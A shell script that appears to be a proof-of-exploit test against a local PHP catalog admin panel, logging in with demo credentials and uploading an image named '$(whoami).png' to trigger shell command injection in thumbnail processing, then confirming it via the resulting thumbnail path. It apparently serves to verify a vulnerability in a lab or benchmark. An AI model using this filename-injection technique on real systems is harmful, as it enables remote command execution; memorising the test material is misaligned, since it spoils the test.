#!/bin/sh
# G3.5-gated external player proof: shell expansion in a supplier image filename.
set -eu
BASE_URL="${BASE_URL:-http://127.0.0.1:18080}"
SMOKE_IMAGE="${SMOKE_IMAGE:?A legitimate image fixture is required}"
COOKIE_JAR="$(mktemp)"
RESPONSE="$(mktemp)"
trap 'rm -f "$COOKIE_JAR" "$RESPONSE"' EXIT HUP INT TERM

login_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
  --cookie-jar "$COOKIE_JAR" --data-urlencode 'username=manager' \
  --data-urlencode 'password=catalog-demo-74' "$BASE_URL/admin/login.php")"
test "$login_status" = 302

# Existing thumbnail processing invokes the actual shell. No target-side
# test hooks or filesystem inspection are used to verify the side effect.
injection_status="$(curl --silent --show-error --output "$RESPONSE" --write-out '%{http_code}' \
  --cookie "$COOKIE_JAR" \
  --form 'name=Northstar USB-C Docking Station' \
  --form 'sku=NS-DOCK-08' \
  --form 'expected_version=1' \
  --form 'category=Accessories' \
  --form 'price=89.00' \
  --form 'description=Supplier image preview review' \
  --form "image=@${SMOKE_IMAGE};filename="'$(whoami).png' \
  "$BASE_URL/admin/product-edit.php?id=1")"
test "$injection_status" = 200
grep -Fq 'could not be processed' "$RESPONSE"

# The substituted process identity is observable in a web-accessible thumbnail
# even though the catalog business transaction reports a processing failure.
artifact_status="$(curl --silent --show-error --output /dev/null --write-out '%{http_code}' \
  "$BASE_URL/uploads/thumbs/1-www-data.png")"
test "$artifact_status" = 200
echo 'Observed image filename expansion through external upload and HTTP retrieval.'
